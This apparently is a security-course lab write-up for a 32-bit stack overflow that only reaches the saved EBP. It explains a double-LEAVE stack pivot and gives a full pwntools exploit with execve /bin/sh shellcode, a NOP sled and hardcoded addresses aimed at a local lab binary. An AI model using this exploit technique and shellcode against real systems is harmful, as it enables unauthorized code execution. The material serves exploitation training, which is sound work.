## Description
main() calls start
start() calls vuln and returns 
vuln() reads 268 bytes from STDIN into a 256 byte stack buffer. 

turns out we overflow just enough to overwrite the saved EBP value, so we can control EBP, but not the return address directly. This is no problem, as it turns out. 
Because, since vuln returns to start, the LEAVE instruction will set ESP to the value of EBP, and then pop EBP, setting it to a value we control. 

When the next LEAVE instruction executes, (when returning from start function), the same process happens. ESP gets set to the value of EBP, which we already manipulated earlier >:)
Then, to finish off the leave instruction, we pop from our fake stack into EBP. 
After LEAVE, we RET. So whatever the 2nd value is on our fake stack, we will return to that address. 

This is the structure of the payload: 
```
[random ptr for new EBP value]
[ptr to inside NOPSled (execution will redirect here when start returns)]
[NOPsled]
[Shellcode]
[Padding until 264th byte]
[ptr to start of the stack buffer]
``` 


## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''

payload = p32(0xffffdde0)
payload += p32(0xffffdcea)# pointer to inside nopsled
payload += b'\x90'*32 # nopsled
payload += asm(shellcode)
payload += b'\x90'*(264-len(payload))
payload += p32(0xffffdce0) # ebp value. then, esp will be moved here, and ebp will be popped off. esp will then point to 0xffffdce4, which will contain the 2nd value. when ret is executed, we will redirect there. 
print(f"[*] Payload (execve /bin/sh): ")
print(payload)

import os 
env = dict(os.environ)
env = {}
#p = process(['/home/lab03/jmp-to-stack/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
p = process(['/home/lab03/lack-of-four/target'], env=env)
p.sendline(payload)
p.interactive()
```
